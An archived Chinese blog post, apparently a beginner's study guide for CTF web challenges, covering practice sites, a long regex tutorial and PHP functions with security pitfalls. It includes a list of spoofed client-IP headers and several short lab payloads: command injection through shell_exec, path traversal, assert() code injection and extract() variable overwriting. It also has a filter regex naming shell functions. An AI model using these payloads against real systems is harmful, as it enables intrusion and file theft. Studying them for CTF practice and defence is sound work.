---
title: CTF·Web
author: Pure Stream
blog_name: PureStream & Marblue
blog_url: https://marblue.pink/
source_url: https://marblue.pink/2025/05/31/Web%E5%9F%BA%E7%A1%80-1
published_at: '2025-05-31'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Web
- Study
summary: Welcome to CTF·Web!
license: 版权归原作者所有
content_hash: sha256:13ad0004b20c67c9f515853f430feb06a5bd083b874287057cd935a1afae0d3d
---

> **原文标题**：CTF·Web
> **作者 / 博客**：Pure Stream（[PureStream & Marblue](https://marblue.pink/)）
> **原文链接**：<https://marblue.pink/2025/05/31/Web%E5%9F%BA%E7%A1%80-1>
> **发布日期**：2025-05-31 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## README

整合作者：Pure Stream

这里是CTF·Web ~~基础~~，每个篇章前如果有标了引用或者参考的文章，完全可以去看他们的文章，或者也可以看看我整理过后的正文。侵权立删

本文适合刚入门的小白想全方位了解CTF·Web，并想参加一些CTF的比赛，也可以用于教学

一编：2025.9.10 完成了大部分内容，涵盖了大部分基础漏洞的技巧

二编：2026.4.9 发现原理性还是不太够，所以准备进行一个补充和删除冗余部分，删除之前基础的标识，标注为 1 的会在最近进行一个补充

三编：2026.4.27 会删除一些比较没用的题目或者是冗余的知识点，然后看看加一点新的进来

## 刷题网站

<https://www.polarctf.com/#/page/challenges> POLAR靶场

[题库 | NSSCTF](https://www.nssctf.cn/problem) NSS

[BUUCTF在线评测](https://buuoj.cn/login?next=%2Fchallenges%3F) BUU

[攻防世界](https://adworld.xctf.org.cn/challenges/list) 攻防世界

[春秋云镜](https://yunjing.ichunqiu.com/login) 春秋云镜（Web渗透）

[CTFHub](https://www.ctfhub.com/#/index) CTFhub

<https://ctftime.org/?ref=www.ctfiot.com> CTFtime，整合了国外的CTF比赛

[HackMyVM](https://hackmyvm.eu/) 渗透Linux/Windows

<https://ctf.show/challenges#> CTFshow

….

## Nginx

```
配置文件存放目录：/etc/nginx
主配置文件：     /etc/nginx/conf/nginx.conf
管理脚本：       /usr/lib64/systemd/system/nginx.service
模块：          /usr/lisb64/nginx/modules
应用程序：       /usr/sbin/nginx
程序默认存放位置： /usr/share/nginx/html
日志默认存放位置： /var/log/nginx
```

## HTTP

改浏览器信息+改本地地址+改地址+VPN+POST/GET…..

![](./images/01.webp)

![](./images/02.webp)

然后如果要求VPN的话就是用`Via`

对于XFF的绕过形式：

```
Client-IP:127.0.0.1
Forwarded-For-Ip: 127.0.0.1
Forwarded-For: 127.0.0.1
Forwarded-For: localhost
Forwarded:127.0.0.1
Forwarded: localhost
True-Client-IP:127.0.0.1
X-Client-IP: 127.0.0.1
X-Custom-IP-Authorization : 127.0.0.1
X-Forward-For: 127.0.0.1
X-Forward: 127.0.0.1
X-Forward: localhost
X-Forwarded-By:127.0.0.1
X-Forwarded-By: localhost
X-Forwarded-For-Original: 127.0.0.1
X-Forwarded-For-original: localhost
X-Forwarded-For: 127.0.0.1
X-Forwarded-For: localhost
X-Forwarded-Server: 127.0.0.1
X-Forwarded-Server: localhost
X-Forwarded: 127.0.0.1
X-Forwarded: localhost
X-Forwared-Host: 127.0.0.1
X-Forwared-Host: localhost
X-Host: 127.0.0.1
X-Host: localhost
X-HTTP-Host-Override : 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Remote-Addr : localhost
X-Remote-IP: 127.0.0.1
```

[[GDOUCTF 2023]EZ WEB | NSSCTF](https://www.nssctf.cn/problem/3740) PUT

[[MoeCTF 2021]Do you know HTTP | NSSCTF](https://www.nssctf.cn/problem/3408)

[BUUCTF在线评测](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]Begin of HTTP) Begin Of HTTP

## Robots协议

Robots 协议（Robots Exclusion Protocol，简称 REP 或 robots.txt 协议）是一套 **由网站自行制定、搜索引擎自愿遵守** 的“君子协定”，用来告诉网络爬虫「哪些网页可以抓、哪些不可以抓」

如果出现在比赛题中：

直接dirsearch扫出来访问，可以看到一些提示或者是Flag

## 正则

[regex101: build, test, and debug regex](https://regex101.com/) 测试正则的

[正则表达式 – 语法 | 菜鸟教程](https://www.runoob.com/regexp/regexp-syntax.html) 参考

介绍常见的正则表达式与语法

(以下一切的语法都可以在上面那个链接做演示)

(Python中想要使用正则需要使用re库)

### **[ABC]**

匹配[…]中的所有字符

例如 **[aeiou]** 匹配字符串 “google runoob taobao” 中所有的 e o u a 字母

然后**[A-Z]**就是匹配A-Z中的所有字母（26个大写字母）

---

### ABC

匹配除了 **[…]** 中字符的所有字符，例如 **[aeiou](#fn_aeiou)** 匹配字符串 “google runoob taobao” 中除了 e o u a 字母的所有字符

---

### .

匹配除换行符（\n、\r）之外的任何单个字符，相等于 **[/n/r](#fn_/n/r)**

---

### [\s\S]

匹配所有。\s 是匹配所有空白符，包括换行，\S 非空白符，不包括换行

**空白符的定义**

- 在正则表达式中，空白符是用来匹配空格、制表符、换行符等不可见字符的特殊字符类。它包括以下几种常见的空白字符：
  - 空格（ ）：就是键盘上的空格键所产生的字符，用于分隔单词等
  - 制表符（\t）：用于在文本中进行水平制表对齐，使文本内容在显示或打印时能够整齐排列
  - 换行符（\n）：用于表示一行文本的结束，新的一行的开始。在不同的操作系统中，换行符可能有所不同，例如在 Windows 系统中是 \r\n，在 Unix/Linux 系统中是 \n
  - 换页符（\f）：较少使用，用于将打印机的打印位置移动到下一页的开头
  - 垂直制表符（\v）：也比较少用，用于垂直方向的制表对齐

**非空白符的定义**

- 非空白符是指除空白符之外的所有可见字符，也可以包括一些不可见的控制字符，但不包括空白符所包含的字符。在正则表达式中，可以用 \S 来表示非空白符。例如，正则表达式 \S+ 可以匹配一个或多个非空白符

---

### \w

匹配字母、下划线、数字

相当于 **[A-Za-z0-9_]**

---

### \d

匹配任意一个阿拉伯数字

相当于 **[0-9]**

---

### /i

忽略大小写，就比如：

```php
preg_match('/php|flag|zlib|ftp|system|shell_exec|exec|file_get_contents|proc_open|fopen|fgets|file_put_contents|file|fread|readfile|stream_get_contents|cat|more|tac|\:|\]|\[|\+|\-|\*|\eval|\^|\`|\"|\<|\>|\\|\/|\ssh/i')
```

这里加了个 **/i**，那你的Php,PhP这种的都会被当作php处理，就防止你进行大小写绕过

---

### 匹配特殊字符 /

你就在 **/** 后面加你想要过滤的

比如:

```
/php|flag|zlib|ftp|system
```

**|** 作为分隔符

如果想要过滤特别字符，比如 **$**,  *, **^**

就要在前面加转义符号 `\`

```php
|\+|\-|\*|\eval|\^|\`|\"|\<|\>|\\|\/|
```

---

### 限定符号

| * | 匹配前面的子表达式零次或多次。例如，**zo*** 能匹配 **“z”** 以及 **“zoo”**。***** 等价于 **{0,}** ，其实就是匹配所以以这个开头的字符串，比如cat /f* |
| --- | --- |
| + | 匹配前面的子表达式一次或多次。例如，**zo+** 能匹配 **“zo”** 以及 “**zoo”**，但不能匹配 **“z”**。**+** 等价于 **{1,}** |
| ? | 匹配前面的子表达式零次或一次。例如，**do(es)?** 可以匹配 **“do”** 、 **“does”**、 **“doxy”** 中的 **“do”** 和 **“does”**。**?** 等价于 **{0,1}**，要是知道flag文件长度，你可以直接**cat /f???**，这就相当于**cat /flag**，但绕过了对flag的过滤 |
| {n} | n 是一个非负整数。匹配确定的 **n** 次。例如，**o{2}** 不能匹配 **“Bob”** 中的 **o**，但是能匹配 **“food”** 中的两个 **o** |
| {n,} | n 是一个非负整数。至少匹配n 次。例如，**o{2,}** 不能匹配 **“Bob”** 中的 **o**，但能匹配 **“foooood”** 中的所有 **o**。**o{1,}** 等价于 **o+**。**o{0,}** 则等价于 **o*** |
| {n,m} | m 和 n 均为非负整数，其中 n <= m。最少匹配 n 次且最多匹配 m 次。例如，**o{1,3}** 将匹配 **“fooooood”** 中的前三个 **o**。**o{0,1}** 等价于 **o?**。请注意在逗号和两个数之间不能有空格 |

E.g

```
/[1-9][0-9]*/
```

1. `[1-9]`：匹配一个1到9之间的数字，即数字不能以0开头
2. `[0-9]*`：匹配**0个或多个**0到9之间的数字

例如：

- 匹配：`1`, `12`, `999`, `1024`
- 不匹配：`0`（以零开头）, `012`（以零开头）, `abc`（非数字）

如果删去了 *

```
/[1-9][0-9]/
```

就只能匹配两位数字了

当然 **/[0-9]{1,2}/** 也可以匹配两位数字，但是允许01，00，02这种的出现

避免这种情况

改进下，匹配 1~99 的正整数表达式如下：

```
/[1-9][0-9]?/
```

或

```
/[1-9][0-9]{0,1}/
```

---

### 贪婪匹配和非贪婪匹配

`*` 和 `+` 限定符都是贪婪的，因为它们会尽可能多的匹配文字，只有在它们的后面加上一个 ? 就可以实现非贪婪或最小匹配

以匹配 HTML 文档为例

```html
<h1>miHoYo</h1>
```

**贪婪：**下面的表达式匹配从开始小于符号 (<) 到关闭 h1 标记的大于符号 (>) 之间的所有内容

```
/<.*>/
```

会匹配整个 `<h1>miHoYo</h1>`

**非贪婪：**如果您只需要匹配开始和结束 h1 标签，下面的非贪婪表达式只匹配 `<h1>`

```
/<.*?>/
```

只会匹配到 `<h1>`

通过在 *****、**+** 或 **?** 限定符之后放置 **?**，该表达式从”贪婪”表达式转换为”非贪婪”表达式或者最小匹配

---

### 定位符

定位符使您能够将正则表达式固定到行首或行尾

定位符用来描述字符串或单词的边界，**^** 和 **$** 分别指字符串的开始与结束，**\b** 描述单词的前或后边界，**\B** 表示非单词边界

正则表达式的定位符有：

| 字符 | 描述 |
| --- | --- |
| ^ | 匹配输入字符串开始的位置。如果设置了 RegExp 对象的 Multiline 属性，^ 还会与 \n 或 \r 之后的位置匹配 |
| $ | 匹配输入字符串结尾的位置。如果设置了 RegExp 对象的 Multiline 属性，$ 还会与 \n 或 \r 之前的位置匹配 |
| \b | 匹配一个单词边界，即字与空格间的位置 |
| \B | 非单词边界匹配 |

**注意**：不能将限定符与定位符一起使用。由于在紧靠换行或者单词边界的前面或后面不能有一个以上位置，因此不允许诸如 **^*** 之类的表达式

若要匹配一行文本开始处的文本，请在正则表达式的开始使用 **^** 字符。不要将 **^** 的这种用法与中括号表达式内的用法混淆

若要匹配一行文本的结束处的文本，请在正则表达式的结束处使用 **$** 字符

若要在搜索章节标题时使用定位点，下面的正则表达式匹配一个章节标题，该**标题只包含两个尾随数字，并且出现在行首**：

```
/^Chapter [1-9][0-9]{0,1}/
```

如果要匹配的是：

```
Chapter 1
Chapter 5
Chapter 10
Chapter 99
Chapter 123
```

那么这段会匹配到：

```
Chapter 1
Chapter 5
Chapter 10
Chapter 99
```

真正的章节标题不仅出现行的开始处，而且它还是该行中仅有的文本。它既**出现在行首又出现在同一行的结尾**。下面的表达式能。通过创建只匹配一行文本的开始和结尾的正则表达式，就可做到这一点

```
/^Chapter [1-9][0-9]{0,1}$/
```

如果匹配：

```
Chapter 1
Chapter 5
Chapter 10
Chapter 99
Chapter 123
Chapter 0
Chapter
Chapter 05
Chapter 1 is referenced in Chapter 3
```

只会匹配到：

```
Chapter 1
Chapter 5
Chapter 10
Chapter 99
```

匹配单词边界稍有不同，但向正则表达式添加了很重要的能力。**单词边界是单词和空格之间的位置**。非单词边界是任何其他位置。下面的表达式匹配单词 Chapter 的开头三个字符，因为这三个字符出现在单词边界后面：

```
/\bCha/
```

如果你输入：

```
Chapter 1
Chaotic
AChapter
Cha
```

- **匹配的内容**：
  - `Chapter 1`（匹配 `Cha`，出现在单词边界）
  - `Chaotic`（匹配 `Cha`，出现在单词边界）
  - `Cha`（匹配整个单词）
- **不匹配的内容**：
  - `AChapter`（`Cha` 不在单词边界）

**\b** 字符的位置是非常重要的。如果它位于要匹配的字符串的开始，它在单词的开始处查找匹配项。如果它位于字符串的结尾，它在单词的结尾处查找匹配项。例如，下面的表达式匹配单词 Chapter 中的字符串 ter，因为它出现在单词边界的前面：

```
/ter\b/
```

如果你输入：

```
preter
alter
terraform
terrestrial
```

- **匹配的内容**：
  - `preter`（匹配 `ter`，出现在单词结尾）
  - `alter`（匹配 `ter`，出现在单词结尾）
- **不匹配的内容**：
  - `terraform`（`ter` 不在单词结尾）
  - `terrestrial`（`ter` 不在单词结尾）

下面的表达式匹配 Chapter 中的字符串 apt，但不匹配 aptitude 中的字符串 apt：

```
/\Bapt/
```

如果你输入：

```
Chapter
apartment
Apt
aptitude
```

- **匹配的内容**：
  - `Chapter`（匹配`apt`，因为出现在非单词边界）
- **不匹配的内容**：
  - `aptitude`（不匹配 `apt`，出现在单词边界）
  - `Apt`（匹配 `Apt` 中的 `Apt`，但 `\B` 确保 `apt` 出现在非单词边界，但在这个例子中 `Apt` 是一个独立的单词，所以不匹配）

字符串 apt 出现在单词 Chapter 中的非单词边界处，但出现在单词 aptitude 中的单词边界处。对于 **\B** 非单词边界运算符，不可以匹配单词的开头或结尾，如果是下面的表达式，就不匹配 Chapter 中的 Cha：

```
\BCha
```

同上原理，不作演示

---

### 选择

用圆括号 **()** 将所有选择项括起来，相邻的选择项之间用 **|** 分隔

**()** 表示捕获分组，**()** 会把每个分组里的匹配的值保存起来， 多个匹配值可以通过数字 n 来查看(**n** 是一个数字，表示第 n 个捕获组的内容)

比如你输入: **/([1-9])([a-z]+)/g**

```
123mihoyo114514zzz22
```

![](./images/03.webp)

可以看到匹配到了两个，这个正则意思是第一位是数字然后后面匹配1或多个小写字母

但用圆括号会有一个副作用，使相关的匹配会被缓存，此时可用 **?:** 放在第一个选项前来消除这种副作用

其中 **?:** 是非捕获元之一，还有两个非捕获元是 **?=** 和 **?!**，这两个还有更多的含义，前者为正向预查，在**任何开始匹配圆括号内的正则表达式模式的位置**来匹配搜索字符串，后者为负向预查，在**任何开始不匹配该正则表达式模式的位置**来匹配搜索字符串

#### **exp1(?=exp2)**

查找exp2前面的exp1

还是沿用刚刚的例子，我们把正则语句改成 **/mihoyo(?=\d)/** 也就是匹配一个数字前面的mihoyo

可以看到：

![](./images/04.webp)

#### **(?<=exp2)exp1**

查找 exp2 后面的 exp1

跟上面差不多，就是换了位置

#### **exp1(?!exp2)**

查找后面不是 exp2 的 exp1

我们把正则改成 **/mihoyo(?![0-9]+)/**

沿用刚刚的例子，发现：

![](./images/05.webp)

匹配失败，而当我们在mihoyo后面加个非数字比如 `-`，那么就匹配得到了：

![](./images/06.webp)

#### **(?<!exp2)exp1**

查找前面不是 exp2 的 exp1

也是和上面一样，但是换了个位置

---

### 反向引用

- **定义与语法** ：反向引用使用特殊字符来表示对前面某个分组的引用，通常用`\`后跟数字来表示。例如，`\1` 表示对第一个捕获组的反向引用，`\2`表示对第二个捕获组的反向引用，依此类推
- **作用与应用场景**
  - **匹配相同内容** ：当需要匹配与前面某个特定模式相同的内容时，反向引用非常有用。例如，在验证某些格式的字符串时，如检查一个字符串是否为形如 `abc-abc` 这种前后部分相同的格式，可以使用反向引用。正则表达式可以写成 `^(\w+)-\1$`，其中`(\w+)`是一个捕获组，匹配前面的单词字符部分，后面的`\1`则表示匹配与第一个捕获组相同的内容
  - **替换操作** ：在使用正则表达式进行字符串替换时，反向引用可以将捕获到的子表达式重新插入到替换后的字符串中。例如，将字符串中的日期格式从 `yyyy-mm-dd` 转换为 `dd-mm-yyyy` ，可以使用正则表达式 `(\d{4})-(\d{2})-(\d{2})` 进行匹配和捕获，然后在替换字符串中使用反向引用，如 $3-$2-$1
  - （在某些语言中，反向引用的表示方式可能不同，例如在 JavaScript 中使用 $1、$2 等，在 Python 中使用 \g<1>、\g<2> 等）

**E.g1**

我现在有一段句子，里面包含多个重复的单词

```
hello hello world world this is is a test test
```

我们可以用：

```
(\b\w+\b)\s+\1
```

来匹配，这里的\b\b就是取边界（边界也是一样的字符，遇到不一样的就不配），然后中间都是相同的字段

`\s+` 负责匹配一个或多个空白符，`\1`就代表示匹配与第一个捕获组相同的内容，比如在这个例子中，第一个捕获组捕捉到的是 `hello`，`\1`就匹配后面也是`hello`的字符串，以此类推它可以捕获全部相同的字段

![](./images/07.webp)

**E.g2**

我们来匹配个URL，比如

```
https://www.example.com:8080/path/to/resource
```

我们用：

```
/(\w+):\/\/([^\:]+)(:\d*)?([^# ]*)/
```

**1. `(\w+)`**

- **含义**: 匹配一个或多个字母、数字或下划线
- **作用**: 用于匹配 URL 的协议部分，例如 `http` 或 `https`

**2. `:\/\/`**

- **含义**: 匹配字面的 `://`
- **作用**: 分隔协议部分和域名部分

**3. `([^/:]+)`**

- **含义**: 匹配一个或多个不是 `/` 或 `:` 的字符
- **作用**: 用于匹配域名部分，例如 `www.example.com`

**4. `(:\d*)?`**

- **含义**:
  - `:`: 匹配字面的 `:`
  - `\d*`: 匹配零个或多个数字
  - `?`: 表示整个部分是可选的。
- **作用**: 用于匹配端口号部分，例如 `:8080`，但这个部分是可选的

**5. `([^# ]*)`**

- **含义**: 匹配零个或多个不是 `#` 或空格的字符
- **作用**: 用于匹配 URL 的路径部分，例如 `/path/to/resource`

![](./images/08.webp)

用Python你可以这样：

```python
import re

url = "https://www.example.com:8080/path/to/resource"
pattern = r'/(\w+):\/\/([^\:]+)(:\d*)?([^# ]*)/'

match = re.match(pattern, url)
if match:
    print("Protocol:", match.group(1))
    print("Domain:", match.group(2))
    print("Port:", match.group(3))
    print("Path:", match.group(4))
else:
    print("No match")
```

## EasyPHP

### PHP函数

（列一些遇到的和基本的）

#### preg_match()

用于执行正则表达式匹配

```php
preg_match($pattern, $subject)
```

`$pattern` 是正则表达式，`$subject` 是要匹配的字符串

#### include()

包含文件，将指定文件的内容嵌入到当前脚本中

#### shell_exec

执行里面的语句

#### parse_str()

- `parse_str()`函数直接将查询参数解析到当前作用域变量中

```php
@parse_str($id); // 未使用第二个参数导致变量覆盖
```

```php
<?php
error_reporting(0);
if (empty($_GET['id'])) {
    show_source(__FILE__);
    die();
} else {
    include 'flag.php';
    $a = "www.baidu.com";
    $result = "";
    $id = $_GET['id'];
    @parse_str($id);
    echo $a[0];
    if ($a[0] == 'www.polarctf.com') {
        $ip = $_GET['cmd'];
        $result .= shell_exec('ping -c 2 ' . $a[0] . $ip);
        if ($result) {
            echo "<pre>{$result}</pre>";
        }
    } else {
        exit('其实很简单！');
    }
}
```

`id=a[]=www.polarctf.com&cmd=;tac f*`

#### is_numeric

```php
bool is_numeric ( mixed $var )
```

如果变量是数值或数值字符串，则返回 `true`，否则返回 `false`

#### strrev

`strrev` 是 PHP 中用于反转字符串的函数。

```php
<?php
echo strrev("Hello World!"); // 输出 "!dlroW olleH"
?>
```

#### mb_strpos

```php
mb_strpos ( string $haystack , string $needle [, int $offset = 0 [, string $encoding = mb_internal_encoding() ]] )
```

1. **`$haystack`**:
   - 必需。要在其中搜索的字符串（主字符串）。
2. **`$needle`**:
   - 必需。要查找的字符或子字符串。
3. **`$offset`**:
   - 可选。指定从哪个位置开始搜索。默认值为 `0`（从字符串开头开始搜索）。
4. **`$encoding`**:
   - 可选。指定字符编码。如果未指定，默认使用 `mb_internal_encoding()` 函数返回的内部编码。

- 返回 `$needle` 在 `$haystack` 中首次出现的位置（从 0 开始计数）。
- 如果未找到 `$needle`，返回 `false`。

**示例代码**

```php
// 查找单个字符的位置
$pos = mb_strpos($string, "世", 0, $encoding);
echo "字符 '世' 的位置: " . $pos; // 输出：字符 '世' 的位置: 7

// 查找子字符串的位置
$pos = mb_strpos($string, "世界", 0, $encoding);
echo "子字符串 '世界' 的位置: " . $pos; // 输出：子字符串 '世界' 的位置: 7

mb_strpos($page . '?', '?'):
mb_strpos 是一个多字节字符串处理函数，用于查找指定字符的位置。
$page . '?' 是为了确保即使 $page 中没有问号 ?，也不会导致 mb_strpos 返回 false。
mb_strpos($page . '?', '?') 的作用是找到 $page 中第一个问号 ? 的位置。
如果 $page 中已经包含问号 ?，则返回问号的位置；如果 $page 中没有问号，则 $page . '?' 会在末尾添加一个问号，返回问号的位置即字符串长度。
```

`?file=source.php%3f../../../../../ffffllllaaaagggg`

#### mb_substr

```php
mb_substr ( string $string , int $start [, int $length = NULL [, string $encoding = mb_internal_encoding() ]] )
```

1. **`$string`**:
   - 必需。原始字符串。
2. **`$start`**:
   - 必需。指定从哪个位置开始截取。如果为正数，从字符串开头向后数 `$start` 个字符的位置开始；如果为负数，从字符串末尾向前数 `$start` 个字符的位置开始。
3. **`$length`**:
   - 可选。指定截取的长度。如果为正数，从 `$start` 位置开始向前数 `$length` 个字符；如果为负数，从 `$start` 位置开始到字符串末尾向前数 `$length` 个字符的位置；如果省略，则截取从 `$start` 到字符串末尾的所有字符。
4. **`$encoding`**:
   - 可选。指定字符编码。如果未指定，默认使用 `mb_internal_encoding()` 函数返回的内部编码。

- 返回从 `$start` 开始，长度为 `$length` 的子字符串。

```php
// 从第7个字符开始截取，长度为2
$sub = mb_substr($string, 7, 2, $encoding);
echo $sub; // 输出：世界

// 从第7个字符开始截取到末尾
$sub = mb_substr($string, 7, NULL, $encoding);
echo $sub; // 输出：世界!

// 从倒数第5个字符开始截取，长度为5
$sub = mb_substr($string, -5, 5, $encoding);
echo $sub; // 输出：, 世界!

// 从倒数第5个字符开始截取到倒数第2个字符
$sub = mb_substr($string, -5, -2, $encoding);
echo $sub; // 输出：, 世
```

#### putenv

1. **`putenv` 函数**:
   - `putenv` 是 PHP 中的一个函数，用于设置环境变量。
   - 语法：`bool putenv ( string $setting )`
   - 参数 `$setting` 是一个字符串，格式为 `"变量名=值"`。
2. **`PATH=/home/rceservice/jail`**:
   - 这是设置 `PATH` 环境变量的值为 `/home/rceservice/jail`。
   - `PATH` 环境变量用于指定系统在查找可执行文件时搜索的目录路径。

假设有一个 PHP 脚本需要执行外部命令 `ls`，并且 `PATH` 被设置为 `/home/rceservice/jail`：

```php
putenv('PATH=/home/rceservice/jail');
system('ls');
```

- 系统会在 `/home/rceservice/jail` 目录下查找 `ls` 命令。
- 如果 `/home/rceservice/jail/ls` 存在，就会执行该文件；否则，会报错。

#### pahinfo()

将传入的路径“字典化”

**var_dump(pathinfo(‘sandox/cfbb870b58817bf7705c0bd826e8dba7/123’));**

```
array(3) {
  ["dirname"]=>
  string(39) "sandox/cfbb870b58817bf7705c0bd826e8dba7"
  ["basename"]=>
  string(3) "123"
  ["filename"]=>
  string(3) "123"
}
```

**var_dump(pathinfo(‘sandox/cfbb870b58817bf7705c0bd826e8dba7/123.txt’));**

```
array(4) {
  ["dirname"]=>
  string(39) "sandox/cfbb870b58817bf7705c0bd826e8dba7"
  ["basename"]=>
  string(7) "123.txt"
  ["extension"]=>
  string(3) "txt"
  ["filename"]=>
  string(3) "123"
}
```

#### file_put_contents()

将结果放进文件中

#### addslashes()

`addslashes`是PHP中的一个字符串处理函数，用于在字符串中的某些特定字符前添加反斜杠（`\`），以确保这些字符在后续的处理过程中不会引起语法错误或安全问题。这些特定字符包括单引号（`'`）、双引号（`"`）、反斜杠（`\`）和NULL字节。

**功能说明**

- **作用**：在字符串中的单引号（`'`）、双引号（`"`）、反斜杠（`\`）和NULL字节前添加反斜杠。
- **目的**：防止这些字符在SQL查询、字符串拼接等操作中引起语法错误或安全问题（如SQL注入）。
- **返回值**：返回处理后的字符串。

**使用示例**

```php
<?php
$str = "Hello 'World'";
$escaped_str = addslashes($str);
echo $escaped_str; // 输出：Hello \'World\'
?>
```

#### extract()

用于从数组中提取元素并将它们导入到当前的符号表中，即将数组的键名作为变量名，键值作为变量值。

很可能会覆盖变量！！！

```php
<?php

$function = @$_GET['f'];

function filter($img){
    $filter_arr = array('php','flag','php5','php4','fl1g');
    $filter = '/'.implode('|',$filter_arr).'/i';
    return preg_replace($filter,'',$img);
}

if($_SESSION){
    unset($_SESSION);
}

$_SESSION["user"] = 'guest';
$_SESSION['function'] = $function;

extract($_POST);
```

当我们传入 `SESSION[flag] = 123` 时，`$SESSION["user"]` 和 `$SESSION['function']` 全部会消失

#### assert()

1. **基本概念**
   - `assert()` 函数是 PHP 中用于断言的内置函数。断言是一种编程概念，它允许程序员在程序代码中放置检查点，以验证程序的状态是否符合预期。在 PHP 中，这个函数默认是启用的，它可以帮助开发者在开发和调试过程中快速发现程序中的逻辑错误。
   - `assert()`函数会将读入的代码当作php执行

E.g

```php
if (isset($_GET['page'])) {
    $page = $_GET['page'];
} else {
    $page = "home";
}

$file = "templates/" . $page . ".php";

assert("strpos('$file', '..') === false") or die("Detected hacking attempt!");
```

先将strpos闭合，然后将后面的语句`'..')===false") or die ("Detected hacking attempt!")`注释掉

然后构造payload：`?page='.phpinfo();//`

`').system("cat templates/flag.php");//`

变为：

```php
assert("strpos('templates/').system("cat templates/flag.php");//.php', '..') === false") or die("Detected hacking attempt!");)
```

只留下:

```php
assert("strpos('templates/').system("cat templates/flag.php");
```

#### uniqid()

`uniqid()` 是 PHP 中的一个函数，用于生成一个唯一的 ID，通常用于创建唯一的标识符，例如文件名、临时标识符等。它基于当前时间戳生成，具有较高的唯一性，但并不是绝对的全球唯一。

```php
<?php
// 基本用法
echo uniqid(); // 输出类似: 55c31b2d67f66

// 带前缀
echo uniqid('prefix_'); // 输出类似: prefix_55c31b2d67f66

// 添加额外熵
echo uniqid('', true); // 输出类似: 55c31b2d7e5e25.43184718
?>
```

#### date()

[CISCN 2023 华北]ez_date | NSSCTF](https://www.nssctf.cn/problem/4096)

PHP 中的 `date()` 函数是一个非常重要的日期和时间处理函数，它能够格式化一个时间戳为更易读的日期和时间形式

**常用格式化参数**

- `d`：表示一个月中的第几天，两位数字，如果是一天则前面补零，如 `01` 到 `31`。
- `m`：表示一年中的第几个月，两位数字，如 `01` 到 `12`。
- `Y`：四位数字完整表示年份，如 `2023`。
- `H`：表示小时，24 小时制，两位数字，如 `00` 到 `23`。
- `i`：表示分，两位数字，如 `00` 到 `59`。
- `s`：表示秒，两位数字，如 `00` 到 `59`。
- `a`：表示 AM 或 PM（上午或下午）。
- `l`:（小写的 L）：完整的星期几的文本名称，如 `Monday`。
- `M`：三个字母缩写的月份名称，如 `Jan`。
- `g` :用于获取小时部分，范围是从 1 到 12。

```php
<?php
// 基本用法，获取当前日期和时间
echo date("Y-m-d H:i:s"); // 输出类似: 2023-10-05 15:30:45

// 格式化特定时间戳
$timestamp = strtotime("2023-10-01 12:00:00");
echo date("l, F j, Y, g:i A", $timestamp); // 输出: Sunday, October 1, 2023, 12:00 PM

// 获取当前的日期和时间中星期几的名称
echo date("l"); // 输出类似: Friday
?>
```

#### @stream_context_create()

`stream_context_create` 是 PHP 中用于创建一个流（stream）上下文的函数。流上下文是为文件流（比如网络请求）配置选项的一个集合，它可以让开发者对流的行为进行自定义，比如设置请求头、超时时间、用户认证等。

**语法**

- `resource stream_context_create ( array $options [, array $params ] )`
- 参数 `options` 是一个关联数组，用于指定不同协议（如 HTTP、FTP 等）的上下文选项，默认值为 NULL。例如，对于 HTTP 请求，可以设置 `header` 选项来添加请求头信息。
- 参数 `params` 是一个关联数组，用于指定上下文的参数，如通知回调函数等，默认值为 NULL。

**使用示例**

- 创建一个 HTTP 请求上下文，设置用户代理和请求头：

```php
$options = [
    'http' => [
        'method' => 'GET',
        'header' => "User-Agent: PHP\r\n",
        'timeout' => 30
    ]
];

$context = stream_context_create($options);

// 使用上下文打开网页并获取内容
$content = file_get_contents('https://www.example.com', false, $context);
```

- 在这个例子中，`stream_context_create` 创建了一个用于 HTTP 协议的上下文，设置了请求方法为 `GET`、添加了用户代理头，并设置了超时时间为 30 秒。然后使用 `file_get_contents` 函数和这个上下文来获取网页的内容。

#### strcmp()

`strcmp` 是一个用于比较两个字符串的函数。

1. **函数原型**
   - `int strcmp ( string $str1 , string $str2 )`
2. **参数**
   - `$str1`：第一个要比较的字符串。
   - `$str2`：第二个要比较的字符串。
3. **返回值**
   - 如果返回值小于 0，表示 `$str1` 小于 `$str2`。
   - 如果返回值等于 0，表示 `$str1` 和 `$str2` 相等。
   - 如果返回值大于 0，表示 `$str1` 大于 `$str2`

#### extract()

`extract()` 是 PHP 中一个用于从数组中将变量导入到当前符号表的函数。它主要用来方便地将数组中的键值对转换为单独的变量。下面详细介绍其使用方法、参数以及注意事项：

**函数定义**

```php
int extract ( array $array [, int $extract_type = EXTR_OVERWRITE [, string $prefix ]] )
```

**参数详解**

- **`$array`** ：必需。要从其中提取变量的数组。
- **`$extract_type`** ：可选。用于指定冲突时的处理方式，默认值为 `EXTR_OVERWRITE`。常见的可选值有：
  - `EXTR_OVERWRITE` ：如果有冲突，覆盖已存在的变量。
  - `EXTR_SKIP` ：如果有冲突，不覆盖已存在的变量。
  - `EXTR_PREFIX_SAME` ：如果有冲突，则给变量添加前缀。
  - `EXTR_PREFIX_ALL` ：给所有变量添加前缀。
  - `EXTR_PREFIX_INVALID` ：仅给无效的或数字的变量名添加前缀。
- **`$prefix`** ：可选。如果指定了前缀类型，需要提供一个前缀。前缀用于区分变量名，避免冲突。

**返回值**

该函数返回成功提取的变量数目。

**使用示例**

```php
$data = ['name' => 'Alice', 'age' => 30];
extract($data);
echo $name; // 输出：Alice
echo $age; // 输出：30
```

**注意事项**

- **变量覆盖风险** ：使用 `extract()` 时需要特别小心，因为它可能导致变量覆盖问题。如果从外部输入（如用户输入）构造的数组中提取变量，可能会无意中覆盖重要的变量，从而引发意外行为或安全漏洞。

```
<?php
// 假设有一个数组，其内容可能来自外部输入（如用户提交的表单数据）
$user_input = array("user_id" => "123", "role" => "admin");

// 现变量有的
$user_id = "456";
$role = "user";

// 使用 extract() 函数提取数组中的变量
extract($user_input);

// 输出结果，查看变量是否被覆盖
echo "User ID: " . $user_id . "\n";
echo "Role: " . $role . "\n";

// 如果 $user_input 数组来自不可信的外部输入，这就可能导致严重的安全问题
?>

//User ID: 123 Role: admin
```

#### getallheaders()

[BUUCTF在线评测](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]R!!C!!E!!)

